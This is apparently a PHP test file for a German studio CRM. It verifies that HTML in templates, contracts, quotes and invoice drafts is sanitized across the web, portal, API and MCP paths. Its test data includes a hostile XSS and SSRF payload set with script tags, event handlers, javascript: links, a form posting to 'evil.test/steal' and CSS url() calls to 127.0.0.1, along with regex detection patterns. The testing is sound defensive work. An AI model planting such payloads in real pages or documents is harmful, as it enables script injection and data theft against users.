<?php

use App\Contracts\Enums\ContractState;
use App\Contracts\Enums\ContractStatus;
use App\Contracts\Models\Contract;
use App\Contracts\Models\ContractSignature;
use App\Documents\Data\DocumentTemplateData;
use App\Documents\Enums\DocumentTemplateType;
use App\Documents\Models\DocumentTemplate;
use App\Documents\Support\DocumentBlockCatalog;
use App\Documents\Support\DocumentRenderer;
use App\Documents\Support\InlineHtmlSanitizer;
use App\Enums\Capability;
use App\Enums\StaffRole;
use App\Integration\Mcp\ApiTool;
use App\Integration\Mcp\CrmServer;
use App\Integration\Models\ApiToken;
use App\Models\StudioSettings;
use App\Payments\Actions\RenderInvoicePdf;
use App\Payments\Enums\PaymentInstallmentStatus;
use App\Payments\Models\CreditNote;
use App\Payments\Models\Invoice;
use App\Payments\Models\InvoiceDraft;
use App\Payments\Models\PaymentInstallment;
use App\Payments\Models\PaymentPlan;
use App\Quotes\Actions\DuplicateQuote;
use App\Quotes\Actions\RenderQuotePdf;
use App\Quotes\Actions\ReviseQuote;
use App\Quotes\Data\QuoteData;
use App\Quotes\Enums\QuoteStatus;
use App\Quotes\Models\Quote;
use App\Support\GotenbergClient;
use App\Support\Surface;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Http\Client\Request as HttpRequest;
use Illuminate\Support\Facades\Cache;
use Illuminate\Support\Facades\Http;
use Illuminate\Support\Facades\Queue;
use Illuminate\Support\Facades\Storage;

uses(RefreshDatabase::class);

function hostileHtmlPayload(): string
{
    return '<p onclick="alert(1)">Sicherer Text {{ contact.name }}</p>'
        .'<script>alert(1)</script>'
        .'<style>@import url("http://127.0.0.1:8000/a.css"); body { background: url("https://evil.test/bg.png"); }</style>'
        .'<iframe src="http://127.0.0.1:3000/health"></iframe>'
        .'<object data="https://evil.test/x.swf"></object>'
        .'<embed src="https://evil.test/x.swf">'
        .'<form action="https://evil.test/steal"><input name="x"><button>Go</button></form>'
        .'<meta http-equiv="refresh" content="0;url=https://evil.test">'
        .'<link rel="stylesheet" href="http://127.0.0.1/internal.css">'
        .'<base href="https://evil.test/">'
        .'<img src="http://127.0.0.1:8000/secret" onerror="alert(1)">'
        .'<svg onload="alert(1)"><image href="https://evil.test/pixel.svg"></image></svg>'
        .'<video poster="https://evil.test/p.jpg"><source src="https://evil.test/v.mp4"></video>'
        .'<audio src="https://evil.test/a.mp3"></audio>'
        .'<a href="javascript:alert(1)" onmouseover="alert(1)">JS-Link</a>'
        .'<a href="data:text/html,<script>alert(1)</script>">Data-Link</a>'
        .'<a href="https://studio.test/info">OK-Link</a>'
        .'<div style="background:url(http://127.0.0.1/ssrf);background-image:url(https://evil.test/bg);color:#191919">Box</div>'
        .'<div style="background:\75rl(https://evil.test/escaped)">Escaped</div>';
}

function assertCleanDocumentHtml(string $html, bool $expectSafeStyle = true): void
{
    $assertion = expect($html)
        ->not->toMatch('/<\s*(script|style|iframe|object|embed|form|input|button|meta|link|base|img|svg|video|audio|source|picture|track)\b/i')
        ->not->toMatch('/\son[a-z]+\s*=/i')
        ->not->toMatch('/javascript\s*:/i')
        ->not->toMatch('/data\s*:\s*text\/html/i')
        ->not->toContain('evil.test')
        ->not->toContain('127.0.0.1')
        ->not->toMatch('/url\s*\(/i')
        ->toContain('Sicherer Text')
        ->toContain('<a href="https://studio.test/info">OK-Link</a>');

    if ($expectSafeStyle) {
        $assertion->toContain('color:#191919');
    }
}

function editorFormattedDocument(): string
{
    return '<h1>Fotovertrag</h1>'
        .'<h2>1. Parteien</h2>'
        .'<p>Hallo <b>Lena</b>, <strong>Jonas</strong>, <i>Team</i> und <em>Gäste</em><br><u>Wichtig</u> <a href="https://studio.test">Web</a> <a href="mailto:hi@studio.test">Mail</a></p>'
        .'<ul><li>Punkt A</li><li>Punkt B</li></ul>'
        .'<ol><li>Schritt 1</li></ol>'
        .'<blockquote><p>Zitat</p><cite>Quelle</cite></blockquote>'
        .'<hr class="doc-rule">'
        .'<table class="doc-table"><thead><tr><th>Leistung</th><th class="doc-num">Betrag</th></tr></thead><tbody><tr><td>Begleitung</td><td class="doc-num">2.400 €</td></tr></tbody></table>'
        .'<div class="doc-cols"><div class="doc-col">Links</div><div class="doc-col">Rechts</div></div>'
        .'<div class="doc-callout">Hinweis</div>'
        .'<div style="padding:12px 16px;border-left:3px solid #1C6870;background:#E7F1F2">Mail-Hinweis</div>'
        .'<div style="height:24px"></div>'
        .'<section class="doc-clause"><h3>Leistung</h3><p>{{ contact.name }} — {{ project.name }}</p></section>'
        .'<ul class="doc-checklist"><li>☒ Enthalten</li><li>☐ Optional</li></ul>'
        .'<p class="doc-fineprint">Kleingedrucktes</p>'
        .'<p class="doc-signature-place">Berlin, den {{ today }}</p>'
        .'<div class="doc-signature"><div class="doc-signature-line"><span class="doc-signature-rule"></span><span class="doc-signature-role">Fotograf</span><span class="doc-signature-name">{{ studio.name }}</span></div></div>'
        .'<div class="doc-pagebreak"></div>';
}

function htmlMcpTool(string $name): ApiTool
{
    return new ApiTool(collect(CrmServer::definitions())->firstWhere('name', $name));
}

function htmlMcpBearer(Capability ...$scopes): ApiToken
{
    $token = ApiToken::factory()->withScopes(...$scopes)->create();
    request()->headers->set('Authorization', 'Bearer '.bearerToken($token));

    return $token;
}

it('sanitizes document templates on Studio store and update including rawHtml blocks', function () {
    $staff = staffMember(StaffRole::Admin);
    $payload = hostileHtmlPayload();

    $this->actingAs($staff, 'staff')
        ->post('/dokumentvorlagen', [
            'name' => 'Testvorlage',
            'type' => DocumentTemplateType::Contract->value,
            'body' => $payload,
            'blocks' => ['blocks' => [['type' => 'rawHtml', 'data' => ['html' => $payload]]]],
        ])
        ->assertRedirect('/dokumentvorlagen');

    $v1 = DocumentTemplate::query()->where('name', 'Testvorlage')->sole();
    assertCleanDocumentHtml($v1->body);
    assertCleanDocumentHtml($v1->blocks['blocks'][0]['data']['html']);

    $this->actingAs($staff, 'staff')
        ->patch("/dokumentvorlagen/{$v1->public_id}", [
            'name' => 'Testvorlage v2',
            'body' => $payload,
            'blocks' => ['blocks' => [['type' => 'rawHtml', 'data' => ['html' => $payload]]]],
        ])
        ->assertRedirect('/dokumentvorlagen');

    $v2 = DocumentTemplate::query()->current()->where('family_id', $v1->family_id)->sole();
    assertCleanDocumentHtml($v2->body);
    assertCleanDocumentHtml($v2->blocks['blocks'][0]['data']['html']);
});

it('sanitizes contract clauses on store and body plus rawHtml blocks on draft and nextFassung update', function () {
    Queue::fake();
    $staff = staffMember(StaffRole::Admin);
    $project = bookedContactProject();
    $template = DocumentTemplate::factory()->create(['type' => DocumentTemplateType::Contract, 'body' => '<p>Vorlage</p>']);
    $payload = hostileHtmlPayload();

    $this->actingAs($staff, 'staff')
        ->post("/auftraege/{$project->public_id}/vertraege", [
            'template' => $template->public_id,
            'clauses' => [
                ['title' => 'Klausel <script>alert(1)</script><img src="http://127.0.0.1/x">', 'text' => $payload],
            ],
        ])
        ->assertRedirect();

    $contract = Contract::query()->sole();
    assertCleanDocumentHtml($contract->body, expectSafeStyle: false);
    expect($contract->blocks['blocks'][0]['data']['title'])->toBe('Klausel ');
    expect($contract->blocks['blocks'][0]['data']['text'])
        ->not->toContain('<script')
        ->not->toContain('127.0.0.1')
        ->not->toContain('evil.test');

    $this->actingAs($staff, 'staff')
        ->patch("/vertraege/{$contract->public_id}", [
            'body' => $payload,
            'blocks' => ['blocks' => [['type' => 'rawHtml', 'data' => ['html' => $payload]]]],
        ])
        ->assertRedirect();

    $contract->refresh();
    assertCleanDocumentHtml($contract->body);
    assertCleanDocumentHtml($contract->blocks['blocks'][0]['data']['html']);

    $contract->markSent();

    $this->actingAs($staff, 'staff')
        ->patch("/vertraege/{$contract->public_id}", [
            'body' => $payload,
            'blocks' => ['blocks' => [['type' => 'rawHtml', 'data' => ['html' => $payload]]]],
        ])
        ->assertRedirect();

    $v2 = Contract::query()->where('version', 2)->sole();
    assertCleanDocumentHtml($v2->body);
    assertCleanDocumentHtml($v2->blocks['blocks'][0]['data']['html']);
});

it('sanitizes letterhead and footer html in studio settings on write', function () {
    $staff = staffMember(StaffRole::Admin);
    $payload = hostileHtmlPayload();

    $this->actingAs($staff, 'staff')
        ->patch('/einstellungen/layout', [
            'document_letterhead_html' => $payload,
            'document_footer_html' => $payload,
        ])
        ->assertRedirect();

    Cache::store('redis')->flush();
    $settings = StudioSettings::query()->firstOrFail();

    assertCleanDocumentHtml($settings->document_letterhead_html);
    assertCleanDocumentHtml($settings->document_footer_html);
});

it('sanitizes quote intro and outro across API, MCP, duplicate, and revise', function () {
    $payload = hostileHtmlPayload();
    $project = bookedContactProject();

    // Legacy quote with unsanitized intro/outro in DB.
    $legacy = Quote::factory()->for($project, 'case')->create([
        'status' => QuoteStatus::Sent,
        'sent_at' => now(),
        'intro' => $payload,
        'outro' => $payload,
    ]);

    // Duplicate sanitizes without touching legacy source.
    $duplicate = app(DuplicateQuote::class)($legacy);
    expect($legacy->fresh()->intro)->toBe($payload)
        ->and($duplicate->intro)->not->toContain('<script')->not->toContain('127.0.0.1')->not->toContain('evil.test')
        ->and($duplicate->outro)->not->toContain('<script')->not->toContain('127.0.0.1')->not->toContain('evil.test');

    // Revise sanitizes without touching legacy predecessor.
    $revised = app(ReviseQuote::class)($legacy);
    expect($legacy->fresh()->intro)->toBe($payload)
        ->and($revised->intro)->not->toContain('<script')->not->toContain('127.0.0.1')->not->toContain('evil.test')
        ->and($revised->outro)->not->toContain('<script')->not->toContain('127.0.0.1')->not->toContain('evil.test');

    // QuoteData sanitizes legacy quote on read (for Studio preview) without modifying DB.
    $data = QuoteData::fromModel($legacy->fresh(['items', 'paymentStages', 'predecessor']));
    expect($data->intro)->not->toContain('<script')->not->toContain('127.0.0.1')->not->toContain('evil.test')
        ->and($legacy->fresh()->intro)->toBe($payload);

    // API write path.
    useSurface(Surface::API);
    $token = ApiToken::factory()->withScopes(Capability::ManageQuotes)->create();

    $apiResponse = $this->withToken(bearerToken($token))
        ->withHeader('Idempotency-Key', 'html-sanitise-quote-1')
        ->patchJson("/api/quotes/{$duplicate->public_id}", [
            'intro' => $payload,
            'outro' => $payload,
        ])
        ->assertOk();

    expect($apiResponse->json('data.intro'))->not->toContain('<script')->not->toContain('127.0.0.1')->not->toContain('evil.test')
        ->and($duplicate->fresh()->intro)->not->toContain('<script')->not->toContain('127.0.0.1');

    // MCP write path.
    htmlMcpBearer(Capability::ManageQuotes);
    CrmServer::tool(htmlMcpTool('update_quote'), [
        'quote' => $revised->public_id,
        'intro' => $payload,
        'outro' => $payload,
    ])->assertOk();

    expect($revised->fresh()->intro)->not->toContain('<script')->not->toContain('127.0.0.1')->not->toContain('evil.test')
        ->and($revised->fresh()->outro)->not->toContain('<script')->not->toContain('127.0.0.1')->not->toContain('evil.test');
});

it('sanitizes legacy contract and legal text output in Portal without rewriting DB rows', function () {
    useSurface(Surface::PORTAL);
    config(['inertia.ssr.enabled' => false]);
    Storage::fake('documents');
    Http::fake(['*/forms/chromium/convert/html' => Http::response('%PDF-legacy', 200)]);

    $payload = hostileHtmlPayload();
    $project = bookedContactProject();
    $project->update(['portal_visible' => true]);
    $contact = $project->contacts()->sole();

    $contractTemplate = DocumentTemplate::factory()->create([
        'type' => DocumentTemplateType::Contract,
        'body' => $payload,
    ]);
    $contract = Contract::factory()->for($project, 'case')->for($contractTemplate, 'template')->create([
        'state' => ContractState::Valid,
        'status' => ContractStatus::Pending,
        'body' => $payload,
    ]);

    $props = $this->actingAs($contact, 'portal')
        ->get("/projekte/{$project->public_id}/vertrag")
        ->assertOk()
        ->viewData('page')['props'];

    assertCleanDocumentHtml($props['contract']['html']);
    // Signed/legacy DB row stays untouched.
    expect($contract->fresh()->body)->toBe($payload);

    // PDF render request to Gotenberg also received sanitized HTML without rewriting DB.
    Http::assertSent(function (HttpRequest $request) {
        $sent = (string) $request->body();

        return str_contains($sent, 'Sicherer Text Lena Meier')
            && ! str_contains($sent, '<script')
            && ! str_contains($sent, '<iframe')
            && ! str_contains($sent, 'evil.test')
            && ! str_contains($sent, '127.0.0.1');
    });

    // Legal text in Portal.
    $legal = DocumentTemplate::factory()->create([
        'type' => DocumentTemplateType::Legal,
        'name' => 'AGB',
        'body' => $payload,
    ]);
    StudioSettings::query()->update(['portal_legal_agb_family' => $legal->family_id]);
    Cache::store('redis')->flush();

    $legalProps = $this->get('/rechtstexte/agb')
        ->assertOk()
        ->viewData('page')['props'];

    assertCleanDocumentHtml($legalProps['body']);
    expect($legal->fresh()->body)->toBe($payload);
});

it('never rewrites signed contracts in DB while sanitizing Studio preview and PDF output for legacy data', function () {
    Storage::fake('documents');
    $staff = staffMember(StaffRole::Admin);
    $payload = hostileHtmlPayload();

    $project = bookedContactProject();
    $template = DocumentTemplate::factory()->create([
        'type' => DocumentTemplateType::Contract,
        'body' => $payload,
        'blocks' => ['blocks' => [['type' => 'rawHtml', 'data' => ['html' => $payload]]]],
    ]);
    $signed = renderedContract($project);
    $signed->update(['body' => $payload, 'blocks' => ['blocks' => [['type' => 'rawHtml', 'data' => ['html' => $payload]]]]]);
    ContractSignature::factory()->for($signed)->create(['contact_id' => $project->contacts()->sole()->id]);

    // Studio preview endpoint sanitizes submitted body AND legacy letterhead/footer.
    StudioSettings::query()->update([
        'document_letterhead_html' => $payload,
        'document_footer_html' => $payload,
    ]);
    Cache::store('redis')->flush();

    $previewHtml = $this->actingAs($staff, 'staff')
        ->post('/dokumentvorlagen/vorschau', [
            'type' => DocumentTemplateType::Contract->value,
            'body' => $payload,
            'project' => $project->public_id,
        ])
        ->assertOk()
        ->getContent();

    // Strip the trusted DocumentRenderer <style> blocks before checking no user CSS/scripts survived.
    $previewBody = preg_replace('/<head>.*?<\/head>/s', '', $previewHtml) ?? $previewHtml;
    assertCleanDocumentHtml($previewBody);

    // DocumentTemplateData and ContractData sanitize legacy rows in memory without touching DB.
    $templateData = DocumentTemplateData::fromModel($template->fresh());
    assertCleanDocumentHtml($templateData->body);
    assertCleanDocumentHtml($templateData->blocks['blocks'][0]['data']['html']);
    expect($template->fresh()->body)->toBe($payload);

    $contractProps = $this->actingAs($staff, 'staff')
        ->get("/auftraege/{$project->public_id}/vertrag")
        ->assertOk()
        ->viewData('page')['props'];
    assertCleanDocumentHtml($contractProps['contract']['body']);
    assertCleanDocumentHtml($contractProps['contract']['blocks']['blocks'][0]['data']['html']);
    expect($signed->fresh()->body)->toBe($payload);

    // RenderQuotePdf also sanitizes legacy quote template + letterhead/footer.
    $quoteTemplate = DocumentTemplate::factory()->create([
        'type' => DocumentTemplateType::Quote,
        'body' => $payload,
    ]);
    $quote = Quote::factory()->for($project, 'case')->create(['intro' => $payload, 'outro' => $payload]);
    $quoteHtml = app(RenderQuotePdf::class)->html($quote);
    $quoteBody = preg_replace('/<head>.*?<\/head>/s', '', $quoteHtml) ?? $quoteHtml;
    assertCleanDocumentHtml($quoteBody);
    expect($quoteTemplate->fresh()->body)->toBe($payload);
});

it('preserves editor formatting, merge fields, studio logo, and PDF rendering', function () {
    Storage::fake('documents');
    // Minimal 1x1 transparent PNG.
    $png = base64_decode('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII=');
    Storage::disk('documents')->put('logos/studio.png', $png);
    StudioSettings::query()->update([
        'logo_path' => 'logos/studio.png',
        'document_letterhead_html' => null,
        'document_footer_html' => '<p class="doc-fineprint">Studio GmbH · Berlin</p>',
    ]);
    Cache::store('redis')->flush();

    $editorHtml = editorFormattedDocument();
    expect(InlineHtmlSanitizer::document($editorHtml))->toBe($editorHtml);

    $wrapped = app(DocumentRenderer::class)->wrap(DocumentTemplateType::Contract, $editorHtml, 'Fotovertrag');

    expect($wrapped)
        ->toContain('<img class="doc-logo" src="data:image/png;base64,')
        ->toContain($editorHtml)
        ->toContain('<p class="doc-fineprint">Studio GmbH · Berlin</p>')
        ->toContain('{{ contact.name }}')
        ->toContain('{{ studio.name }}');

    // Render real PDF via Gotenberg when reachable to verify output stays intact.
    $gotenbergUrl = config('services.gotenberg.url');
    if (is_string($gotenbergUrl) && $gotenbergUrl !== '') {
        try {
            if (Http::timeout(2)->get(rtrim($gotenbergUrl, '/').'/health')->successful()) {
                $pdf = app(GotenbergClient::class)->htmlToPdf($wrapped);
                expect($pdf)->toStartWith('%PDF-');
            }
        } catch (Throwable) {
            // Gotenberg unreachable in this environment.
        }
    }
});

it('sanitizes intro and outro in invoice and credit note drafts across Studio, API, MCP, and legacy reads', function () {
    $staff = staffMember(StaffRole::Admin);
    $project = bookedContactProject();
    $contact = $project->contacts()->sole();
    $payload = '<p onclick="alert(1)">Text</p><script>alert(1)</script><img src=x onerror=alert(1)>';

    // Studio invoice draft store & update.
    $this->actingAs($staff, 'staff')
        ->post('/rechnungen/entwuerfe', [
            'case_id' => $project->public_id,
            'intro' => $payload,
            'outro' => $payload,
        ])
        ->assertRedirect();

    $studioDraft = InvoiceDraft::query()->sole();
    expect($studioDraft->payload['intro'])->toBe('<p>Text</p>')
        ->and($studioDraft->payload['outro'])->toBe('<p>Text</p>');

    $this->actingAs($staff, 'staff')
        ->put("/rechnungen/entwuerfe/{$studioDraft->public_id}", [
            'case_id' => $project->public_id,
            'intro' => $payload,
            'outro' => $payload,
        ])
        ->assertRedirect();

    $studioDraft->refresh();
    expect($studioDraft->payload['intro'])->toBe('<p>Text</p>')
        ->and($studioDraft->payload['outro'])->toBe('<p>Text</p>');

    // Paid invoice for credit-note drafts.
    $invoice = Invoice::create([
        'case_id' => $project->id,
        'contact_id' => $contact->id,
        'number' => 'RE-2026-0101',
        'issued_at' => now(),
    ]);
    $plan = PaymentPlan::factory()->for($project, 'case')->create(['total' => 10000]);
    PaymentInstallment::factory()->for($plan, 'plan')->create([
        'invoice_id' => $invoice->id,
        'amount' => 10000,
        'paid_amount' => 10000,
        'status' => PaymentInstallmentStatus::Paid,
    ]);

    // Studio credit-note draft save.
    $this->actingAs($staff, 'staff')
        ->put("/rechnungen/{$invoice->public_id}/gutschrift/entwurf", [
            'intro' => $payload,
            'outro' => $payload,
            'reason' => 'Korrektur',
        ])
        ->assertRedirect();

    $cnDraft = $invoice->creditNoteDraft()->sole();
    expect($cnDraft->payload['intro'])->toBe('<p>Text</p>')
        ->and($cnDraft->payload['outro'])->toBe('<p>Text</p>');

    // Legacy unsanitized DB rows must be sanitized on Studio read without rewriting DB.
    $studioDraft->update(['payload' => [...$studioDraft->payload, 'intro' => $payload, 'outro' => $payload]]);
    $cnDraft->update(['payload' => [...$cnDraft->payload, 'intro' => $payload, 'outro' => $payload]]);

    $invoicePage = $this->actingAs($staff, 'staff')
        ->get("/rechnungen/entwuerfe/{$studioDraft->public_id}")
        ->assertOk()
        ->viewData('page')['props'];
    expect($invoicePage['draft']['payload']['intro'])->toBe('<p>Text</p>')
        ->and($invoicePage['draft']['payload']['outro'])->toBe('<p>Text</p>')
        ->and($studioDraft->fresh()->payload['intro'])->toBe($payload);

    $cnPage = $this->actingAs($staff, 'staff')
        ->get("/rechnungen/{$invoice->public_id}/gutschrift/neu")
        ->assertOk()
        ->viewData('page')['props'];
    expect($cnPage['draft']['intro'])->toBe('<p>Text</p>')
        ->and($cnPage['draft']['outro'])->toBe('<p>Text</p>')
        ->and($cnDraft->fresh()->payload['intro'])->toBe($payload);

    // API read of legacy drafts + API write of new/updated drafts.
    useSurface(Surface::API);
    $token = ApiToken::factory()->withScopes(Capability::ManageContracts)->create();

    $this->withToken(bearerToken($token))
        ->getJson("/api/invoice-drafts/{$studioDraft->public_id}")
        ->assertOk()
        ->assertJsonPath('data.payload.intro', '<p>Text</p>')
        ->assertJsonPath('data.payload.outro', '<p>Text</p>');
    expect($studioDraft->fresh()->payload['intro'])->toBe($payload);

    $this->withToken(bearerToken($token))
        ->getJson("/api/invoices/{$invoice->public_id}/credit-note-draft")
        ->assertOk()
        ->assertJsonPath('data.intro', '<p>Text</p>')
        ->assertJsonPath('data.outro', '<p>Text</p>');
    expect($cnDraft->fresh()->payload['intro'])->toBe($payload);

    $apiCreated = $this->withToken(bearerToken($token))
        ->withHeader('Idempotency-Key', 'api-invoice-draft-xss-1')
        ->postJson('/api/invoice-drafts', [
            'case_id' => $project->public_id,
            'intro' => $payload,
            'outro' => $payload,
        ])
        ->assertCreated();
    expect($apiCreated->json('data.payload.intro'))->toBe('<p>Text</p>');
    $apiDraft = InvoiceDraft::findByPublicId($apiCreated->json('data.id'));
    expect($apiDraft->payload['intro'])->toBe('<p>Text</p>')
        ->and($apiDraft->payload['outro'])->toBe('<p>Text</p>');

    $this->withToken(bearerToken($token))
        ->withHeader('Idempotency-Key', 'api-invoice-draft-xss-2')
        ->putJson("/api/invoice-drafts/{$apiDraft->public_id}", [
            'case_id' => $project->public_id,
            'intro' => $payload,
            'outro' => $payload,
        ])
        ->assertOk();
    expect($apiDraft->fresh()->payload['intro'])->toBe('<p>Text</p>');

    $this->withToken(bearerToken($token))
        ->withHeader('Idempotency-Key', 'api-cn-draft-xss-1')
        ->putJson("/api/invoices/{$invoice->public_id}/credit-note-draft", [
            'intro' => $payload,
            'outro' => $payload,
            'reason' => 'Korrektur',
        ])
        ->assertOk()
        ->assertJsonPath('data.intro', '<p>Text</p>');
    expect($invoice->creditNoteDraft()->first()->payload['intro'])->toBe('<p>Text</p>');

    // MCP write paths.
    htmlMcpBearer(Capability::ManageContracts);
    CrmServer::tool(htmlMcpTool('create_invoice_draft'), [
        'case_id' => $project->public_id,
        'intro' => $payload,
        'outro' => $payload,
    ])->assertOk();
    expect(InvoiceDraft::query()->latest('id')->first()->payload['intro'])->toBe('<p>Text</p>');

    CrmServer::tool(htmlMcpTool('update_invoice_draft'), [
        'draft' => $apiDraft->public_id,
        'case_id' => $project->public_id,
        'intro' => $payload,
        'outro' => $payload,
    ])->assertOk();
    expect($apiDraft->fresh()->payload['intro'])->toBe('<p>Text</p>');

    CrmServer::tool(htmlMcpTool('save_credit_note_draft'), [
        'invoice' => $invoice->public_id,
        'intro' => $payload,
        'outro' => $payload,
        'reason' => 'Korrektur',
    ])->assertOk();
    expect($invoice->creditNoteDraft()->first()->payload['intro'])->toBe('<p>Text</p>');
});

it('excludes the url-only image block from DocumentBlockCatalog', function () {
    foreach (DocumentTemplateType::cases() as $type) {
        expect(DocumentBlockCatalog::allows($type, 'image'))->toBeFalse()
            ->and(collect(DocumentBlockCatalog::paletteFor($type))->pluck('type')->all())->not->toContain('image');
    }
});

it('preserves valid merge-field hrefs and strips unsafe resolved merge-field hrefs', function () {
    $staff = staffMember(StaffRole::Admin);
    $project = bookedContactProject();
    $body = '<p><a href="{{ studio.website }}">Web</a></p>';

    $this->actingAs($staff, 'staff')
        ->post('/dokumentvorlagen', [
            'name' => 'Linkvorlage',
            'type' => DocumentTemplateType::Contract->value,
            'body' => $body,
        ])
        ->assertRedirect('/dokumentvorlagen');

    $template = DocumentTemplate::query()->where('name', 'Linkvorlage')->sole();
    expect($template->body)->toBe($body);

    StudioSettings::query()->update(['website' => 'https://studio.test']);
    Cache::store('redis')->flush();

    $safePreview = $this->actingAs($staff, 'staff')
        ->post('/dokumentvorlagen/vorschau', [
            'type' => DocumentTemplateType::Contract->value,
            'body' => $body,
            'project' => $project->public_id,
        ])
        ->assertOk()
        ->getContent();
    expect($safePreview)->toContain('<a href="https://studio.test">Web</a>');

    // Unsafe resolved value must have its href stripped.
    StudioSettings::query()->update(['website' => 'javascript:alert(1)']);
    Cache::store('redis')->flush();

    $unsafePreview = $this->actingAs($staff, 'staff')
        ->post('/dokumentvorlagen/vorschau', [
            'type' => DocumentTemplateType::Contract->value,
            'body' => $body,
            'project' => $project->public_id,
        ])
        ->assertOk()
        ->getContent();
    expect($unsafePreview)->toContain('<a>Web</a>')
        ->and($unsafePreview)->not->toContain('javascript:');

    // Portal contract and legal text output also validate resolved merge-field hrefs.
    useSurface(Surface::PORTAL);
    config(['inertia.ssr.enabled' => false]);
    Storage::fake('documents');
    Http::fake(['*/forms/chromium/convert/html' => Http::response('%PDF-ok', 200)]);

    $project->update(['portal_visible' => true]);
    $contact = $project->contacts()->sole();
    Contract::factory()->for($project, 'case')->for($template, 'template')->create([
        'state' => ContractState::Valid,
        'status' => ContractStatus::Pending,
        'body' => $body,
    ]);

    $portalProps = $this->actingAs($contact, 'portal')
        ->get("/projekte/{$project->public_id}/vertrag")
        ->assertOk()
        ->viewData('page')['props'];
    expect($portalProps['contract']['html'])->toBe('<p><a>Web</a></p>');

    StudioSettings::query()->update(['website' => 'https://studio.test']);
    Cache::store('redis')->flush();

    $portalSafeProps = $this->actingAs($contact, 'portal')
        ->get("/projekte/{$project->public_id}/vertrag")
        ->assertOk()
        ->viewData('page')['props'];
    expect($portalSafeProps['contract']['html'])->toBe('<p><a href="https://studio.test">Web</a></p>');
});

it('sanitizes credit-note template prose before layout assembly so unclosed tags cannot swallow the layout', function () {
    $project = bookedContactProject();
    $contact = $project->contacts()->sole();
    $template = DocumentTemplate::factory()->create([
        'type' => DocumentTemplateType::CreditNote,
        'body' => '<p>Gutschrift-Text</p><style>unclosed',
    ]);
    $invoice = Invoice::create([
        'case_id' => $project->id,
        'contact_id' => $contact->id,
        'number' => 'RE-2026-0102',
        'issued_at' => now(),
    ]);
    $plan = PaymentPlan::factory()->for($project, 'case')->create(['total' => 10000]);
    PaymentInstallment::factory()->for($plan, 'plan')->create([
        'invoice_id' => $invoice->id,
        'amount' => 10000,
        'paid_amount' => 10000,
        'status' => PaymentInstallmentStatus::Paid,
    ]);
    $creditNote = CreditNote::create([
        'invoice_id' => $invoice->id,
        'number' => 'GS-2026-0001',
        'issued_at' => now(),
        'template_id' => $template->id,
        'amount' => 5000,
        'reason' => 'Teilerstattung',
    ]);

    $html = app(RenderInvoicePdf::class)->forCreditNote($creditNote);

    expect($html)
        ->toContain('Gutschrift-Text')
        ->toContain('Teilerstattung')
        ->not->toContain('unclosed');
});

it('scopes template preview project resolution to visible projects', function () {
    $staff = staffMember(StaffRole::Admin);
    $project = bookedContactProject();
    $project->update(['name' => 'Geheimprojekt-X']);
    $staff->syncPermissions([Capability::ManageContracts->value]);

    // Remove ViewAllCases by switching role to Contributor (no ViewAllCases) while keeping ManageContracts directly.
    $staff->syncRoles([StaffRole::Contributor->value]);
    $staff->givePermissionTo(Capability::ManageContracts->value);

    $html = $this->actingAs($staff->fresh(), 'staff')
        ->post('/dokumentvorlagen/vorschau', [
            'type' => DocumentTemplateType::Contract->value,
            'body' => '<p>{{ project.name }}</p>',
            'project' => $project->public_id,
        ])
        ->assertOk()
        ->getContent();

    expect($html)->not->toContain('Geheimprojekt-X');
});
